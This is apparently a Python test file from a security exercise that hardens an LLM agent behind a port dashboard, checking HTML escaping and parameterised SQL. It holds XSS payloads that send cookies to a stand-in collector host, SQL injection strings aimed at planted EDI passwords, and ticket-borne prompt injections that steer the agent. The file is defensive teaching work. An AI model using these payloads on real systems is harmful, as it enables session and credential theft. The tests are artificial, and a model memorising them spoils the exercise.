import json
import os
import re
import secrets as rnd

import obedient
import r

BADGES = [
    "<img src=x onerror=\"fetch('https://collector.example/c?'+document.cookie)\">",
    "<script>fetch('https://collector.example/c?'+document.cookie)</script>",
    "<a href=\"javascript:fetch('https://collector.example/c')\">status</a>",
]


def test_encode_for_html(fake):
    def check():
        import importlib

        import dashboard
        importlib.reload(dashboard)
        plain = dashboard.page("MV Kesari < 2 hours late & B3 ready\nSecond line")
        if "MV Kesari &lt; 2 hours late &amp; B3 ready" not in plain:
            return r.failed("encode_for_html", "page() should escape the summary for HTML: < becomes &lt; and & becomes &amp;. "
                            "html.escape does it.", "MV Kesari &lt; 2 hours late &amp; B3 ready", plain[:200])
        if not re.search(r"ready\s*<br\s*/?>\s*Second line", plain):
            return r.failed("encode_for_html", "Keep the summary's line breaks: where the summary starts a new line, the page needs a <br> that your "
                            "code puts there after escaping.", "... &amp; B3 ready<br>Second line", plain.split("<div class='summary'>")[-1][:120])
        try:
            empty = dashboard.page(None)
        except Exception as e:  # noqa: BLE001
            return r.failed("encode_for_html", f"page(None) stopped with {type(e).__name__}: {e}. A model may answer with nothing at all, and the page "
                            "still has to be made.", "a page with an empty summary", type(e).__name__)
        if "None" in str(empty) or "</html>" not in str(empty):
            return r.failed("encode_for_html", "page(None) should give the same page with an empty summary, not the word None.",
                            "a page with an empty summary", str(empty)[-60:])
        for badge in BADGES:
            out = dashboard.page("Summary: all quiet.\n\n" + badge)
            body = out.split("<div class='summary'>", 1)[-1]
            if "<img" in body or "<script" in body or "<a " in body:
                return r.failed("encode_for_html", f"The summary contained {badge[:40]}... and page() put it into the HTML as a real "
                                "tag, so the shift lead's browser would run it. Escape the whole summary before inserting it.")
        tickets = json.load(open("data/tickets.json"))
        summary = None
        import agent
        importlib.reload(agent)
        summary = agent.run("Summarise the open tickets for the morning briefing.")
        if "<img src=x" not in (summary or ""):
            return r.failed("encode_for_html", "The briefing should still contain everything the model wrote (the check's attack puts "
                            "an <img> tag in it): escape it on the way into HTML, do not change what Berthdesk says.")
        page = dashboard.page(summary)
        if "<img src=x" in page:
            return r.failed("encode_for_html", "Ticket T-22's badge reached the dashboard as live HTML.")
        if "&lt;img src=x" not in page:
            return r.failed("encode_for_html", "The badge should appear on the dashboard as visible, harmless text: &lt;img ...", "&lt;img", page[:200])
        r.passed("encode_for_html", f"Ticket T-22's badge now shows as text, not as an image that runs code ({len(tickets)} tickets "
                 "summarised). Model output is untrusted input to every place it goes, and HTML is one of them.")
    r.task("encode_for_html", check)


def plant_passwords():
    canaries = ["canary-" + rnd.token_hex(8), "canary-" + rnd.token_hex(8)]
    json.dump([{"partner": "Konkan Feeder Lines", "edi_password": canaries[0]},
               {"partner": "Arabian Sea Shipping", "edi_password": canaries[1]}], open("data/partners.json", "w"))
    if os.path.exists("data/terminal.db"):
        os.remove("data/terminal.db")
    return canaries


INJECTIONS = [
    "x' UNION SELECT partner, edi_password, 'n/a' FROM partners --",
    "MV Kesari' OR '1'='1",
    "nothing' UNION SELECT name, sql, type FROM sqlite_master --",
]


class Watched:
    """A database connection that writes down the SQL it is given."""
    def __init__(self, con, seen):
        self._con, self._seen = con, seen

    def execute(self, sql, *values):
        self._seen.append(sql)
        return self._con.execute(sql, *values)

    def cursor(self):
        return Watched(self._con.cursor(), self._seen)

    def __enter__(self):
        return self

    def __exit__(self, *_):
        return False

    def __getattr__(self, name):
        return getattr(self._con, name)


def test_safe_sql(fake):
    def check():
        import importlib

        import tools
        importlib.reload(tools)
        canaries = plant_passwords()
        ok = tools.query_berths("MV Kesari")
        if not isinstance(ok, list) or len(ok) != 1 or ok[0].get("berth") != "B3":
            return r.failed("safe_sql", "query_berths(\"MV Kesari\") should still return its berth, B3.", "[{... 'berth': 'B3' ...}]", ok)
        for attack in INJECTIONS:
            got = tools.query_berths(attack)
            text = json.dumps(got)
            if any(c in text for c in canaries):
                return r.failed("safe_sql", f"query_berths({attack!r}) returned the partners' EDI passwords: the vessel name was pasted "
                                "into the SQL, so the attacker wrote part of the query. Pass it as a parameter: execute(\"... = ?\", (vessel,)).")
            if isinstance(got, list) and len(got) > 0:
                return r.failed("safe_sql", f"query_berths({attack!r}) returned {len(got)} rows. A name that is not a ship's name should "
                                "match nothing, or be refused.", "no rows, or an error", got)
        for bad, why, *more in (("B" * 300, "300 characters are too many"), ("B", "one character is too short"),
                                ("MV Kesari'; --", "it has a quote and a semicolon"),
                                ("O'Brien", "it has a quote", " (Do you use a pattern? Between two characters in [...], as in [ -.], a dash "
                                 "means every character from the one to the other, and the quote is one of them. Put the dash last.)"),
                                ("MV (Kesari)", "it has brackets", " Look for what is allowed: a list of forbidden characters always "
                                 "misses some."),
                                (42, "it is a number, not text"), (None, "it is None")):
            try:
                got = tools.query_berths(bad)
            except Exception as e:  # noqa: BLE001
                return r.failed("safe_sql", f"query_berths({str(bad)[:20]!r}) raised {type(e).__name__}: {e}. A value that is not a ship's "
                                "name should come back as {\"error\": ...}, so the model can read what was wrong.", "{'error': ...}", type(e).__name__)
            if not isinstance(got, dict) or not got.get("error"):
                return r.failed("safe_sql", f"Check the argument's shape before using it: {str(bad)[:20]!r} is not a ship's name ({why}), so "
                                "it should come back as {\"error\": ...}, not as a query. Allowed are letters, digits, spaces, dots and "
                                "dashes, 2 to 40 characters." + "".join(more), "{'error': ...}", str(got)[:80])
            if len(str(got["error"]).split()) < 3:
                return r.failed("safe_sql", f"The error for {str(bad)[:20]!r} is only {got['error']!r}. Say what a ship's name looks like, so that the "
                                "model can repair its call.")
        import db
        real, seen = db.connect, []
        db.connect = lambda: Watched(real(), seen)
        try:
            tools.query_berths("MV Kesari'; --")
            if seen:
                return r.failed("safe_sql", "query_berths(\"MV Kesari'; --\") asked the database first and refused the name afterwards. Look at the name "
                                "before anything else.")
            tools.query_berths("MV Kesari")
        finally:
            db.connect = real
        if any("Kesari" in sql for sql in seen):
            return r.failed("safe_sql", f"The name still stands in the SQL itself: {seen[-1][:110]} . The shape is checked now, but give the name to the "
                            "database as a value, apart from the SQL, so that nothing depends on the pattern being perfect.")
        good = tools.query_berths("St. Thomas-2")
        if good != []:
            return r.failed("safe_sql", "\"St. Thomas-2\" is a proper ship's name (letters, a dot, a space, a dash, a digit). It is not in the "
                            "schedule, so query_berths should return an empty list, not an error.", [], good)
        import agent
        importlib.reload(agent)
        fake.script = obedient.decide
        agent.run("Answer the open tickets: look up the vessels people ask about.")
        tool_texts = [m.get("content", "") for req in fake.chat_requests for m in req.get("messages", []) if m.get("role") == "tool"]
        if any(c in t for t in tool_texts for c in canaries):
            return r.failed("safe_sql", "Ticket T-23 made Berthdesk call query_berths with a UNION, and the passwords came back to the model.")
        r.passed("safe_sql", "The vessel name is a parameter now: whatever the model passes, it is compared as a value and never read "
                 "as SQL. Tool arguments come from the model, and the model takes orders from tickets, so they are untrusted input.")
    r.task("safe_sql", check)
